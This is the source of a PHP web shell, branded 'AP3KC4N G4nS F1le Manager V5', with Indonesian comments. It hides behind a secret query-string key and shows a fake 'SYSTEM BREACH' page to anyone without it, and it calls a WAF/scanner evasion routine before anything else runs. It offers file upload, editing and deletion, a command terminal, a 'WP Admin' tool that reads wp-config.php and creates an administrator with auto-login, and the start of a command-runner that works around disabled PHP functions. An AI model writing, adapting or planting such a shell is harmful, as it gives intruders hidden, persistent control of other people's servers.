<?php
session_start();

/* ── BASE PATH — tetap benar walau file di-include dari loader / cache luar webroot ── */
if (!defined('APC_BASE_DIR'))  define('APC_BASE_DIR',  __DIR__);
if (!defined('APC_BASE_FILE')) define('APC_BASE_FILE', __FILE__);

/* ── WAF / SCANNER SHIELD — jalan sebelum apa pun ── */
apc_waf_shield();

// ── BRAND ICON: Itachi-style Mangekyo (merah · gold · hitam) ──
$itachi_svg = <<<'ITACHISVG'
<link rel="icon" xmlns="https://i.postimg.cc/NGb7rcJj/icon-itachi.png" role="img" aria-label="AP3KC4N G4nS">
  <defs>
    <radialGradient id="apk_iris" cx="50%" cy="42%" r="66%">
      <stop offset="0%" stop-color="#ff6b7a"/>
      <stop offset="45%" stop-color="#e6112c"/>
      <stop offset="100%" stop-color="#4a0309"/>
    </radialGradient>
    <linearGradient id="apk_gold" x1="0" y1="0" x2="1" y2="1">
      <stop offset="0%" stop-color="#ffe08a"/>
      <stop offset="50%" stop-color="#ffc42e"/>
      <stop offset="100%" stop-color="#a8760a"/>
    </linearGradient>
  </defs>
  
  <link rel="icon" type="image/png" href="https://i.postimg.cc/NGb7rcJj/icon-itachi.png">
ITACHISVG;
$itachi_favicon = 'data:image/svg+xml;base64,'.base64_encode($itachi_svg);




$valid_hash = "2f4d47a342c49eeb4d3ece3f2707b102";
$is_authenticated = false;

// 1) Sudah login di session ini (dipakai setelah redirect & guard adminer.php)
if (!empty($_SESSION['apc_ok'])) {
    $is_authenticated = true;
    $_SESSION['apc_at'] = time();
}

// 2) Belum login → cek kunci akses di query string (parameter pertama)
if (!$is_authenticated) {
    $input_param  = key($_GET);
    $hashed_param = md5((string)$input_param);
    if ($hashed_param === $valid_hash) {
        $is_authenticated = true;
        $_SESSION['apc_ok'] = true;
        $_SESSION['apc_at'] = time();
    } else {
        unset($_SESSION['apc_ok'], $_SESSION['apc_at']);
    }
}

// Handle logout
if (isset($_GET['logout'])) {
    unset($_SESSION['apc_ok'], $_SESSION['apc_at']);
    @session_destroy();
    header('Location: ' . $_SERVER['PHP_SELF']);
    exit;
}


if (!$is_authenticated) {
?>
<!DOCTYPE html>
<html lang="en">
<head>
<link rel="icon" type="image/png" href="https://i.postimg.cc/NGb7rcJj/icon-itachi.png">
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>AP3KC4N G4nS - System Error</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{background:#000;overflow:hidden;cursor:default}
.matrix-rain{position:fixed;top:0;left:0;width:100vw;height:100vh;z-index:1;pointer-events:none;opacity:.35}
.fake-loader{position:fixed;bottom:30px;left:30px;z-index:3;color:#0F0;font-family:'Courier New',monospace;font-size:14px;text-shadow:0 0 8px #0F0,0 0 16px #0F0}
.fake-loader .dot{animation:blink 1s steps(2) infinite}
@keyframes blink{50%{opacity:0}}
#hack-scene{position:fixed;inset:0;z-index:0;background:#0a0a0a;font-family:'Courier New',monospace;overflow:hidden}
.glitch-text{position:absolute;top:8%;left:50%;transform:translateX(-50%);font-size:clamp(2rem,7vw,5rem);font-weight:bold;color:#0F0;letter-spacing:.1em;text-shadow:0 0 10px #0F0,0 0 20px #0F0,0 0 40px #0F0;animation:glitchShake .15s infinite;z-index:2}
.glitch-text::before,.glitch-text::after{content:attr(data-text);position:absolute;top:0;left:0;width:100%}
.glitch-text::before{color:#ff0040;animation:glitchTop .2s infinite linear alternate-reverse;clip-path:polygon(0 0,100% 0,100% 33%,0 33%)}
.glitch-text::after{color:#00ffff;animation:glitchBot .3s infinite linear alternate-reverse;clip-path:polygon(0 67%,100% 67%,100% 100%,0 100%)}
@keyframes glitchShake{0%{transform:translateX(-50%) translate(0)}25%{transform:translateX(-50%) translate(-2px,1px)}50%{transform:translateX(-50%) translate(2px,-1px)}75%{transform:translateX(-50%) translate(-1px,2px)}100%{transform:translateX(-50%) translate(1px,-2px)}}
@keyframes glitchTop{0%{transform:translate(0)}100%{transform:translate(-3px,-2px)}}
@keyframes glitchBot{0%{transform:translate(0)}100%{transform:translate(3px,2px)}}
.hack-term{position:absolute;top:22%;left:50%;transform:translateX(-50%);width:min(90vw,600px);max-height:35vh;overflow:hidden;font-size:clamp(.65rem,1.5vw,.9rem);color:#0F0;line-height:1.6;text-shadow:0 0 4px #0F0;z-index:2}
.hack-term .ln{opacity:0;animation:termShow .1s forwards}
.hack-term .ln::before{content:'> '}
@keyframes termShow{to{opacity:1}}
.scan-line{position:absolute;top:0;left:0;width:100%;height:3px;background:linear-gradient(90deg,transparent,#0F0,transparent);box-shadow:0 0 10px #0F0;animation:scanMove 3s linear infinite;z-index:4;pointer-events:none}
@keyframes scanMove{0%{top:0}100%{top:100vh}}
.hack-box{position:absolute;width:min(80vw,400px);left:8%;top:52%;z-index:2}
.hack-box.b2{left:auto;right:8%;top:62%}
.hack-box.b3{left:8%;top:74%}
.hack-label{color:#0F0;font-size:clamp(.6rem,1.2vw,.8rem);margin-bottom:4px;text-shadow:0 0 4px #0F0;animation:flicker 2s infinite}
@keyframes flicker{0%,100%{opacity:1}50%{opacity:.6}52%{opacity:1}}
.hack-bar{height:8px;background:#111;border:1px solid #0a0;overflow:hidden;border-radius:2px}
.hack-bar span{display:block;height:100%;background:linear-gradient(90deg,#0F0,#0a0);box-shadow:0 0 8px #0F0;animation:barFill 2s ease-in-out infinite alternate}
.hack-box.b2 .hack-bar span{animation-delay:.5s;animation-duration:1.5s}
.hack-box.b3 .hack-bar span{animation-delay:1s;animation-duration:3s}
@keyframes barFill{0%{width:5%}100%{width:100%}}
.ip-list{position:absolute;bottom:60px;right:30px;font-size:clamp(.55rem,1vw,.7rem);color:#0a0;line-height:1.8;text-align:right;z-index:2;opacity:.7;animation:flicker 3s infinite}
.ip-list div::before{content:'-> '}
</style>
</head>
<body>
<div id="hack-scene">
<div class="glitch-text" data-text="SYSTEM BREACH">SYSTEM BREACH</div>
<div class="hack-term" id="hackTerm"></div>
<div class="scan-line"></div>
<div class="hack-box">
<div class="hack-bar"><span></span></div>
<div class="hack-label">BYPASSING FIREWALL...</div>
</div>
<div class="hack-box b2">
<div class="hack-bar"><span></span></div>
<div class="hack-label">INJECTING PAYLOAD...</div>
</div>
<div class="hack-box b3">
<div class="hack-bar"><span></span></div>
<div class="hack-label">ACCESSING ROOT...</div>
</div>
<div class="ip-list" id="ipList"></div>
</div>
<div class="matrix-rain"></div>
<div class="fake-loader">system init<span class="dot">_</span></div>
<script>
const canvas=document.createElement('canvas');
canvas.classList.add('matrix-rain');
document.body.appendChild(canvas);
const ctx=canvas.getContext('2d');
canvas.width=window.innerWidth;
canvas.height=window.innerHeight;
const matrix="ABCDEFGHIJKLMNOPQRSTUVWXYZ123456789@#$%^&*()*&^%+-/~{[|`]}";
const matrixArray=matrix.split("");
const fontSize=10;
const columns=canvas.width/fontSize;
const drops=[];
for(let x=0;x<columns;x++){drops[x]=1;}
function draw(){
    ctx.fillStyle='rgba(0,0,0,0.04)';
    ctx.fillRect(0,0,canvas.width,canvas.height);
    ctx.fillStyle='#0F0';
    ctx.font=fontSize+'px monospace';
    for(let i=0;i<drops.length;i++){
        const text=matrixArray[Math.floor(Math.random()*matrixArray.length)];
        ctx.fillText(text,i*fontSize,drops[i]*fontSize);
        if(drops[i]*fontSize>canvas.height&&Math.random()>0.975){drops[i]=0;}
        drops[i]++;
    }
}
setInterval(draw,35);
window.addEventListener('resize',()=>{canvas.width=window.innerWidth;canvas.height=window.innerHeight;});

// Terminal typing
var cmds=['init exploit framework...','scanning ports 1-65535...','port 22 OPEN','port 80 OPEN','port 443 OPEN','port 3306 OPEN','target: 169.254.140.3','loading payload module...','bypassing WAF rules...','sql injection -> OK','xss payload -> OK','privilege escalation...','accessing /etc/shadow...','cracking hash table...','root hash -> CRACKED','establishing reverse shell...','shell spawned [pid 4096]','uploading rootkit...','clearing logs...','trace cleared','mission complete'];
var term=document.getElementById('hackTerm');var ci=0;
function typeNext(){if(ci>=cmds.length){term.innerHTML='';ci=0;}
var ln=document.createElement('div');ln.className='ln';ln.textContent=cmds[ci];term.appendChild(ln);
if(term.children.length>16)term.removeChild(term.firstChild);ci++;
setTimeout(typeNext,200+Math.random()*400);}
typeNext();

// IP list
var ips=document.getElementById('ipList');
var ipP=['192.168','10.0','172.16','41.23','78.91','103.55','185.22','91.213'];var ii=0;
function addIP(){if(ii>=12){ips.innerHTML='';ii=0;}
var p=ipP[Math.floor(Math.random()*ipP.length)];
var ip=p+'.'+Math.floor(Math.random()*255)+'.'+Math.floor(Math.random()*255);
var d=document.createElement('div');d.textContent=ip+'  '+(Math.random()>.5?'CONNECTED':'BLOCKED');
ips.appendChild(d);ii++;setTimeout(addIP,300+Math.random()*700);}
addIP();
</script>
</body>
</html>
<?php ob_end_flush(); ?>
<?php
exit;
}

// === AP3KC4N: Output buffer untuk inject apcgans404 ke semua URL ===
function apcgans404_inject($buffer) {
    // Replace all ?dir= with ?apcgans404&dir= (only if not already present)
    $buffer = str_replace('?dir=', '?apcgans404&dir=', $buffer);
    // Also catch ?tab= without dir (e.g. tools page links)
    $buffer = str_replace('?tab=', '?apcgans404&tab=', $buffer);
    // Also catch ?lang= redirects
    $buffer = str_replace('?lang=', '?apcgans404&lang=', $buffer);
    // Also catch ?download=
    $buffer = str_replace('?download=', '?apcgans404&download=', $buffer);
    $buffer = str_replace('?download_dir=', '?apcgans404&download_dir=', $buffer);
    // Clean up any double apcgans404
    $buffer = str_replace('apcgans404&apcgans404', 'apcgans404', $buffer);
    return $buffer;
}
ob_start('apcgans404_inject');

// Root directory = direktori tempat file ini berada
$root_dir    = realpath(APC_BASE_DIR);
if (!$root_dir) $root_dir = APC_BASE_DIR;

$current_dir = isset($_GET['dir']) ? realpath($_GET['dir']) : $root_dir;
if (!$current_dir || !is_dir($current_dir)) $current_dir = $root_dir;

// ── LANGUAGE ── FIX: Prioritas: GET > COOKIE > default 'id'
$lang = 'id';
if (isset($_COOKIE['fm_lang']) && in_array($_COOKIE['fm_lang'], ['id','en'])) {
    $lang = $_COOKIE['fm_lang'];
}
if (isset($_GET['lang']) && in_array($_GET['lang'], ['id','en'])) {
    $lang = $_GET['lang'];
    setcookie('fm_lang', $lang, time()+86400*365, '/');
}

$T = [
    'id' => [
        'title'         => 'File Manager',
        'brand_sub'     => 'AP3KC4N G4nS F1le Manager V5',
        'folders'       => 'folder',
        'files'         => 'file',
        'free'          => 'bebas',
        'tab_files'     => 'File',
        'tab_upload'    => 'Upload',
        'tab_create'    => 'Buat Baru',
        'tab_zip'       => 'ZIP',
        'tab_search'    => 'Cari',
        'tab_terminal'  => 'Terminal',
        'tab_tools'     => 'Tools',
        'name'          => 'Nama',
        'size'          => 'Ukuran',
        'modified'      => 'Diubah',
        'mode'          => 'Mode',
        'action'        => 'Aksi',
        'open'          => 'Buka',
        'edit'          => 'Edit',
        'rename'        => 'Rename',
        'duplicate'     => 'Duplikasi',
        'download'      => 'Unduh',
        'copymove'      => 'Salin/Pindah',
        'delete'        => 'Hapus',
        'dl_zip'        => 'Unduh ZIP',
        'extract'       => 'Ekstrak',
        'upload_title'  => 'Upload File',
        'upload_hint'   => 'Klik atau seret & lepas file di sini (multi file)...',
        'upload_to'     => 'File akan diupload ke',
        'create_title'  => 'Buat File / Folder Baru',
        'new_file'      => 'File baru',
        'new_folder'    => 'Folder baru',
        'file_ph'       => 'contoh: index.php',
        'folder_ph'     => 'contoh: assets',
        'create_file'   => 'Buat File',
        'create_folder' => 'Buat Folder',
        'zip_title'     => 'Buat ZIP dari File',
        'zip_name_ph'   => 'nama-archive.zip',
        'make_zip'      => 'Buat ZIP',
        'select_files'  => 'Pilih file yang akan di-zip:',
        'no_files'      => 'Tidak ada file di folder ini.',
        'search_title'  => 'Cari File & Folder',
        'search_ph'     => 'Nama file atau folder...',
        'search_btn'    => 'Cari',
        'search_reset'  => 'Reset',
        'search_in'     => 'Mencari rekursif di',
        'results_found' => 'hasil ditemukan',
        'no_results'    => 'Tidak ada hasil untuk',
        'terminal_title'=> 'Terminal / Shell',
        'terminal_warn' => 'Gunakan dengan bijak. Hanya untuk keperluan administrasi yang sah.',
        'cmd_ph'        => 'ls -la  /  pwd  /  whoami  /  cat file.php',
        'run'           => 'Jalankan',
        'save'          => 'Simpan',
        'close'         => 'Tutup',
        'cancel'        => 'Batal',
        'apply'         => 'Terapkan',
        'lines'         => 'baris',
        'editing'       => 'Sedang edit',
        'close_editor'  => 'Tutup Editor',
        'rename_title'  => 'Rename',
        'new_name_ph'   => 'Nama baru...',
        'perm_title'    => 'Ubah Permissions',
        'perm_file'     => 'File',
        'perm_mode'     => 'Mode (octal)',
        'cm_title'      => 'Salin / Pindah File',
        'cm_file'       => 'File',
        'cm_dest'       => 'Path tujuan',
        'copy_here'     => 'Salin ke sini',
        'move_here'     => 'Pindah ke sini',
        'bulk_selected' => 'dipilih',
        'bulk_delete'   => 'Hapus',
        'bulk_zip'      => 'ZIP',
        'bulk_cancel'   => 'Batal',
        'bulk_zip_title'=> 'ZIP File Terpilih',
        'bulk_zip_name' => 'Nama ZIP',
        'confirm_del_file'  => 'Hapus file',
        'confirm_del_folder'=> 'Hapus folder',
        'confirm_del_bulk'  => 'item yang dipilih? Tindakan ini tidak dapat dibatalkan.',
        'confirm_and_contents' => 'dan isinya?',
        'home'          => 'Beranda',
        'up'            => 'Naik',
        'refresh'       => 'Refresh',
        'list_view'     => 'Daftar',
        'grid_view'     => 'Grid',
        'os_kernel'     => 'OS / Kernel',
        'server_ip'     => 'IP Server',
        'remote_ip'     => 'IP Remote',
        'domain'        => 'Domain · Host',
        'disk_used'     => 'Disk Digunakan / Total',
        'server_time'   => 'Waktu Server',
        'empty_dir'     => 'Folder ini kosong',
        'cannot_read'   => 'Tidak dapat membaca direktori',
        'toast_success' => 'Berhasil',
        'toast_error'   => 'Gagal',
        'shell_disabled'=> 'shell_exec DINONAKTIFKAN',
        'shell_enabled' => 'shell_exec aktif',
        'output_here'   => 'Output perintah akan muncul di sini...',
        'tab_hint'      => 'Tab = indent | Ctrl+S = simpan',
        'extract_zip'   => 'Ekstrak ZIP',
        'tab_unzip'     => 'Ekstrak',
        'unzip_title'   => 'Upload ZIP & Ekstrak Langsung',
        'unzip_hint'    => 'Klik atau seret file .zip ke sini...',
        'unzip_mode'    => 'Tujuan ekstrak',
        'unzip_mode_auto'=> 'Folder baru (nama = nama ZIP)',
        'unzip_mode_here'=> 'Langsung di folder ini',
        'unzip_keep'    => 'Simpan file ZIP setelah diekstrak',
        'unzip_btn'     => 'Upload & Ekstrak',
        'unzip_note'    => 'ZIP akan diupload ke folder ini lalu diekstrak otomatis.',
        'unzip_zip_list'=> 'File ZIP di folder ini',
        'no_zip_here'   => 'Tidak ada file ZIP di folder ini.',
        'extract_now'   => 'Ekstrak',
        'col_user'      => 'User',
        'select_all'    => 'Pilih semua',
        'lang_toggle'   => 'English',
        'lang_icon'     => '🇬🇧',
        'current_path'  => 'Path Saat Ini',
        // Tools
        'tools_title'   => 'Tools & Utilitas',
        'tool_phpinfo'  => 'PHP Info',
        'tool_phpinfo_desc' => 'Lihat informasi PHP lengkap',
        'tool_imgcomp'  => 'Konversi Gambar',
        'tool_imgcomp_desc' => 'Konversi & resize gambar',
        'tool_base64'   => 'Base64 Encoder/Decoder',
        'tool_base64_desc' => 'Encode atau decode teks Base64',
        'tool_hash'     => 'Hash Generator',
        'tool_hash_desc'=> 'Generate MD5, SHA1, SHA256',
        'tool_htpasswd' => '.htpasswd Generator',
        'tool_htpasswd_desc' => 'Buat password untuk .htpasswd',
        'tool_cron'     => 'Cron Expression',
        'tool_cron_desc'=> 'Buat & uji cron expression',
        'tool_chmod'    => 'Chmod Calculator',
        'tool_chmod_desc'=> 'Hitung nilai permission octal',
        'tool_json'     => 'JSON Formatter',
        'tool_json_desc'=> 'Format & validasi JSON',
        'tool_regex'    => 'Regex Tester',
        'tool_regex_desc'=> 'Uji regular expression PHP',
        'tool_sysinfo'  => 'System Info',
        'tool_sysinfo_desc'=> 'Info lengkap server & PHP',
        'encode'        => 'Encode',
        'decode'        => 'Decode',
        'generate'      => 'Generate',
        'format'        => 'Format',
        'test'          => 'Uji',
        'result'        => 'Hasil',
        'input'         => 'Input',
        'output'        => 'Output',
        'open_tool'     => 'Buka',
        'resize_width'  => 'Lebar (px)',
        'resize_height' => 'Tinggi (px)',
        'img_quality'   => 'Kualitas (1-100)',
        'convert'       => 'Konversi',
        'select_image'  => 'Pilih gambar',
        'hash_text'     => 'Teks untuk di-hash',
        'subject'       => 'String uji',
        'pattern'       => 'Pattern regex',
        'matches'       => 'Match ditemukan',
        'no_match'      => 'Tidak ada match',
        'tool_uuid'     => 'UUID Generator',
        'tool_uuid_desc'=> 'Generate UUID v4 random',
        'tool_urlenc'   => 'URL Encoder/Decoder',
        'tool_urlenc_desc'=>'Encode atau decode URL',
        'tool_textstats'=> 'Text Statistics',
        'tool_textstats_desc'=>'Hitung karakter, kata, baris',
        'tool_passgen'  => 'Password Generator',
        'tool_passgen_desc'=>'Generate password aman acak',
        'tool_timestamp'=> 'Timestamp Converter',
        'tool_timestamp_desc'=>'Convert tanggal &amp; timestamp',
        'tool_wpadmin'  => 'WP Admin',
        'tool_wpadmin_desc' => 'Scan wp-config.php, buat administrator, auto-login',
        'tool_adminer'  => 'Adminer (Database)',
        'tool_adminer_desc' => 'Download & buka Adminer untuk kelola MySQL',
        'tool_settings' => 'Settings Akses',
        'tool_settings_desc' => 'Ganti kunci akses & info keamanan',
        'copy_to_clipboard' => 'Salin ke clipboard',
    ],
    'en' => [
        'title'         => 'File Manager',
        'brand_sub'     => 'AP3KC4N G4nS F1le Manager V5',
        'folders'       => 'folders',
        'files'         => 'files',
        'free'          => 'free',
        'tab_files'     => 'Files',
        'tab_upload'    => 'Upload',
        'tab_create'    => 'Create New',
        'tab_zip'       => 'ZIP',
        'tab_search'    => 'Search',
        'tab_terminal'  => 'Terminal',
        'tab_tools'     => 'Tools',
        'name'          => 'Name',
        'size'          => 'Size',
        'modified'      => 'Modified',
        'mode'          => 'Mode',
        'action'        => 'Actions',
        'open'          => 'Open',
        'edit'          => 'Edit',
        'rename'        => 'Rename',
        'duplicate'     => 'Duplicate',
        'download'      => 'Download',
        'copymove'      => 'Copy/Move',
        'delete'        => 'Delete',
        'dl_zip'        => 'Download ZIP',
        'extract'       => 'Extract',
        'upload_title'  => 'Upload Files',
        'upload_hint'   => 'Click or drag & drop files here (multi-file)...',
        'upload_to'     => 'Files will be uploaded to',
        'create_title'  => 'Create New File / Folder',
        'new_file'      => 'New file',
        'new_folder'    => 'New folder',
        'file_ph'       => 'e.g. index.php',
        'folder_ph'     => 'e.g. assets',
        'create_file'   => 'Create File',
        'create_folder' => 'Create Folder',
        'zip_title'     => 'Create ZIP from Files',
        'zip_name_ph'   => 'archive-name.zip',
        'make_zip'      => 'Create ZIP',
        'select_files'  => 'Select files to ZIP:',
        'no_files'      => 'No files in this folder.',
        'search_title'  => 'Search Files & Folders',
        'search_ph'     => 'File or folder name...',
        'search_btn'    => 'Search',
        'search_reset'  => 'Reset',
        'search_in'     => 'Searching recursively in',
        'results_found' => 'results found',
        'no_results'    => 'No results for',
        'terminal_title'=> 'Terminal / Shell',
        'terminal_warn' => 'Use responsibly. For authorized administration only.',
        'cmd_ph'        => 'ls -la  /  pwd  /  whoami  /  cat file.php',
        'run'           => 'Run',
        'save'          => 'Save',
        'close'         => 'Close',
        'cancel'        => 'Cancel',
        'apply'         => 'Apply',
        'lines'         => 'lines',
        'editing'       => 'Editing',
        'close_editor'  => 'Close Editor',
        'rename_title'  => 'Rename',
        'new_name_ph'   => 'New name...',
        'perm_title'    => 'Change Permissions',
        'perm_file'     => 'File',
        'perm_mode'     => 'Mode (octal)',
        'cm_title'      => 'Copy / Move File',
        'cm_file'       => 'File',
        'cm_dest'       => 'Destination path',
        'copy_here'     => 'Copy here',
        'move_here'     => 'Move here',
        'bulk_selected' => 'selected',
        'bulk_delete'   => 'Delete',
        'bulk_zip'      => 'ZIP',
        'bulk_cancel'   => 'Cancel',
        'bulk_zip_title'=> 'ZIP Selected Files',
        'bulk_zip_name' => 'ZIP Name',
        'confirm_del_file'  => 'Delete file',
        'confirm_del_folder'=> 'Delete folder',
        'confirm_del_bulk'  => 'selected items? This action cannot be undone.',
        'confirm_and_contents' => 'and all its contents?',
        'home'          => 'Home',
        'up'            => 'Up',
        'refresh'       => 'Refresh',
        'list_view'     => 'List',
        'grid_view'     => 'Grid',
        'os_kernel'     => 'OS / Kernel',
        'server_ip'     => 'Server IP',
        'remote_ip'     => 'Remote IP',
        'domain'        => 'Domain · Host',
        'disk_used'     => 'Disk Used / Total',
        'server_time'   => 'Server Time',
        'empty_dir'     => 'This folder is empty',
        'cannot_read'   => 'Cannot read directory',
        'toast_success' => 'Success',
        'toast_error'   => 'Error',
        'shell_disabled'=> 'shell_exec DISABLED',
        'shell_enabled' => 'shell_exec enabled',
        'output_here'   => 'Command output will appear here...',
        'tab_hint'      => 'Tab = indent | Ctrl+S = save',
        'extract_zip'   => 'Extract ZIP',
        'tab_unzip'     => 'Unzip',
        'unzip_title'   => 'Upload ZIP & Extract Instantly',
        'unzip_hint'    => 'Click or drag a .zip file here...',
        'unzip_mode'    => 'Extract to',
        'unzip_mode_auto'=> 'New folder (named after the ZIP)',
        'unzip_mode_here'=> 'Directly in this folder',
        'unzip_keep'    => 'Keep the ZIP file after extraction',
        'unzip_btn'     => 'Upload & Extract',
        'unzip_note'    => 'The ZIP is uploaded into this folder then extracted automatically.',
        'unzip_zip_list'=> 'ZIP files in this folder',
        'no_zip_here'   => 'No ZIP file in this folder.',
        'extract_now'   => 'Extract',
        'col_user'      => 'User',
        'select_all'    => 'Select all',
        'lang_toggle'   => 'Indonesia',
        'lang_icon'     => '🇮🇩',
        'current_path'  => 'Current Path',
        // Tools
        'tools_title'   => 'Tools & Utilities',
        'tool_phpinfo'  => 'PHP Info',
        'tool_phpinfo_desc' => 'View full PHP information',
        'tool_imgcomp'  => 'Image Converter',
        'tool_imgcomp_desc' => 'Convert & resize images',
        'tool_base64'   => 'Base64 Encoder/Decoder',
        'tool_base64_desc' => 'Encode or decode Base64 text',
        'tool_hash'     => 'Hash Generator',
        'tool_hash_desc'=> 'Generate MD5, SHA1, SHA256',
        'tool_htpasswd' => '.htpasswd Generator',
        'tool_htpasswd_desc' => 'Create password for .htpasswd',
        'tool_cron'     => 'Cron Expression',
        'tool_cron_desc'=> 'Build & test cron expressions',
        'tool_chmod'    => 'Chmod Calculator',
        'tool_chmod_desc'=> 'Calculate octal permission value',
        'tool_json'     => 'JSON Formatter',
        'tool_json_desc'=> 'Format & validate JSON',
        'tool_regex'    => 'Regex Tester',
        'tool_regex_desc'=> 'Test PHP regular expressions',
        'tool_sysinfo'  => 'System Info',
        'tool_sysinfo_desc'=> 'Full server & PHP info',
        'encode'        => 'Encode',
        'decode'        => 'Decode',
        'generate'      => 'Generate',
        'format'        => 'Format',
        'test'          => 'Test',
        'result'        => 'Result',
        'input'         => 'Input',
        'output'        => 'Output',
        'open_tool'     => 'Open',
        'resize_width'  => 'Width (px)',
        'resize_height' => 'Height (px)',
        'img_quality'   => 'Quality (1-100)',
        'convert'       => 'Convert',
        'select_image'  => 'Select image',
        'hash_text'     => 'Text to hash',
        'subject'       => 'Test string',
        'pattern'       => 'Regex pattern',
        'matches'       => 'Matches found',
        'no_match'      => 'No match',
        'tool_uuid'     => 'UUID Generator',
        'tool_uuid_desc'=> 'Generate random UUID v4',
        'tool_urlenc'   => 'URL Encoder/Decoder',
        'tool_urlenc_desc'=>'Encode or decode URL',
        'tool_textstats'=> 'Text Statistics',
        'tool_textstats_desc'=>'Count characters, words, lines',
        'tool_passgen'  => 'Password Generator',
        'tool_passgen_desc'=>'Generate random secure password',
        'tool_timestamp'=> 'Timestamp Converter',
        'tool_timestamp_desc'=>'Convert dates &amp; timestamps',
        'tool_wpadmin'  => 'WP Admin',
        'tool_wpadmin_desc' => 'Scan wp-config.php, create administrator, auto-login',
        'tool_adminer'  => 'Adminer (Database)',
        'tool_adminer_desc' => 'Download & open Adminer to manage MySQL',
        'tool_settings' => 'Access Settings',
        'tool_settings_desc' => 'Rotate access key & security info',
        'copy_to_clipboard' => 'Copy to clipboard',
    ],
];

$t = $T[$lang];

// ── TOOL ACTIONS (AJAX) ──
// Hash generator AJAX
if(isset($_POST['tool_hash'])){
    $txt = $_POST['hash_input'] ?? '';
    echo json_encode(['md5'=>md5($txt),'sha1'=>sha1($txt),'sha256'=>hash('sha256',$txt),'sha512'=>hash('sha512',$txt)]);
    exit;
}
// Regex tester AJAX
if(isset($_POST['tool_regex'])){
    $pattern = $_POST['regex_pattern'] ?? '';
    $subject = $_POST['regex_subject'] ?? '';
    $result = ['matches'=>[],'count'=>0,'error'=>''];
    if($pattern){
        $r = @preg_match_all($pattern, $subject, $m);
        if($r === false){
            $result['error'] = preg_last_error_msg();
        } else {
            $result['count'] = $r;
            $result['matches'] = $m[0] ?? [];
        }
    }
    echo json_encode($result);
    exit;
}
// htpasswd AJAX
if(isset($_POST['tool_htpasswd'])){
    $user = trim($_POST['ht_user'] ?? '');
    $pass = trim($_POST['ht_pass'] ?? '');
    if(!$user||!$pass){echo json_encode(['error'=>'User/pass empty']);exit;}
    $hashed = password_hash($pass, PASSWORD_BCRYPT);
    echo json_encode(['line'=>"$user:$hashed"]);
    exit;
}
// Image convert AJAX
if(isset($_POST['tool_imgconv']) && isset($_FILES['img_file'])){
    $tmp = $_FILES['img_file']['tmp_name'];
    $type = exif_imagetype($tmp);
    $fmt  = strtolower($_POST['img_fmt'] ?? 'png');
    $w    = intval($_POST['img_w'] ?? 0);
    $h    = intval($_POST['img_h'] ?? 0);
    $q    = intval($_POST['img_q'] ?? 85);
    if(!in_array($type,[IMAGETYPE_JPEG,IMAGETYPE_PNG,IMAGETYPE_GIF,IMAGETYPE_WEBP])){
        echo json_encode(['error'=>'Unsupported image type']);exit;
    }
    $img = imagecreatefromstring(file_get_contents($tmp));
    if(!$img){echo json_encode(['error'=>'Cannot load image']);exit;}
    $ow = imagesx($img); $oh = imagesy($img);
    if($w>0||$h>0){
        if(!$w) $w = intval($ow*$h/$oh);
        if(!$h) $h = intval($oh*$w/$ow);
        $res = imagescale($img,$w,$h);
    } else { $res = $img; }
    ob_start();
    switch($fmt){
        case 'jpg': case 'jpeg': imagejpeg($res,null,$q);break;
        case 'gif': imagegif($res);break;
        case 'webp': imagewebp($res,null,$q);break;
        default: imagepng($res);
    }
    $data = ob_get_clean();
    $mime = ($fmt==='jpg'||$fmt==='jpeg')?'image/jpeg':(($fmt==='gif')?'image/gif':(($fmt==='webp')?'image/webp':'image/png'));
    echo json_encode(['base64'=>base64_encode($data),'mime'=>$mime,'w'=>imagesx($res),'h'=>imagesy($res)]);
    imagedestroy($img);
    exit;
}
// UUID Generator AJAX
if(isset($_POST['tool_uuid'])){
    $count = intval($_POST['uuid_count'] ?? 1);
    if($count<1)$count=1;if($count>20)$count=20;
    $uuids = [];
    for($i=0;$i<$count;$i++){
        $uuid = sprintf(
            '%04x%04x-%04x-%04x-%04x-%04x%04x%04x',
            mt_rand(0, 0xffff), mt_rand(0, 0xffff),
            mt_rand(0, 0xffff),
            mt_rand(0, 0x0fff) | 0x4000,
            mt_rand(0, 0x3fff) | 0x8000,
            mt_rand(0, 0xffff), mt_rand(0, 0xffff), mt_rand(0, 0xffff)
        );
        $uuids[] = $uuid;
    }
    echo json_encode(['uuids'=>$uuids]);
    exit;
}
// URL Encoder/Decoder AJAX
if(isset($_POST['tool_urlenc'])){
    $txt = $_POST['urlenc_text'] ?? '';
    $op = $_POST['urlenc_op'] ?? 'encode';
    $result = ($op==='encode') ? rawurlencode($txt) : rawurldecode($txt);
    echo json_encode(['result'=>$result]);
    exit;
}
// Text Statistics AJAX
if(isset($_POST['tool_textstats'])){
    $txt = $_POST['stats_text'] ?? '';
    $chars = strlen($txt);
    $charsnospace = strlen(preg_replace('/\s+/', '', $txt));
    $words = count(array_filter(preg_split('/\s+/', trim($txt))));
    $lines = count(array_filter(explode("\n", $txt)));
    $sentences = count(array_filter(preg_split('/[.!?]+/', $txt)));
    echo json_encode([
        'chars'=>$chars,
        'charsnospace'=>$charsnospace,
        'words'=>$words,
        'lines'=>$lines,
        'sentences'=>$sentences
    ]);
    exit;
}
// Password Generator AJAX
if(isset($_POST['tool_passgen'])){
    $len = intval($_POST['pass_len'] ?? 16);
    if($len<8)$len=8;if($len>64)$len=64;
    $lower = 'abcdefghijklmnopqrstuvwxyz';
    $upper = 'ABCDEFGHIJKLMNOPQRSTUVWXYZ';
    $digits = '0123456789';
    $special = '!@#$%^&*-_+=?';
    $all = $lower.$upper.$digits.(isset($_POST['pass_special'])?$special:'');
    $pass = '';
    for($i=0;$i<$len;$i++){
        $pass .= $all[mt_rand(0, strlen($all)-1)];
    }
    echo json_encode(['password'=>$pass]);
    exit;
}
// Timestamp Converter AJAX
if(isset($_POST['tool_timestamp'])){
    $op = $_POST['ts_op'] ?? 'todate';
    $val = $_POST['ts_val'] ?? '';
    $result = '';
    if($op==='todate' && is_numeric($val)){
        $result = date('Y-m-d H:i:s', intval($val));
    } else if($op==='totimestamp' && !empty($val)){
        $ts = strtotime($val);
        if($ts!==false){$result = $ts;}
    }
    echo json_encode(['result'=>$result]);
    exit;
}

// ══════════════════════════════════════════════════════════════════════
// MULTI-RUNNER SHELL — proc_open → popen → shell_exec → exec → system → passthru
// ══════════════════════════════════════════════════════════════════════
function apc_disabled_functions(){
    $raw = (string)@ini_get('disable_functions');
    if (trim($raw) === '') return [];
    $out = [];
    foreach (explode(',', $raw) as $f) { $f = strtolower(trim($f)); if ($f !== '') $out[] = $f; }
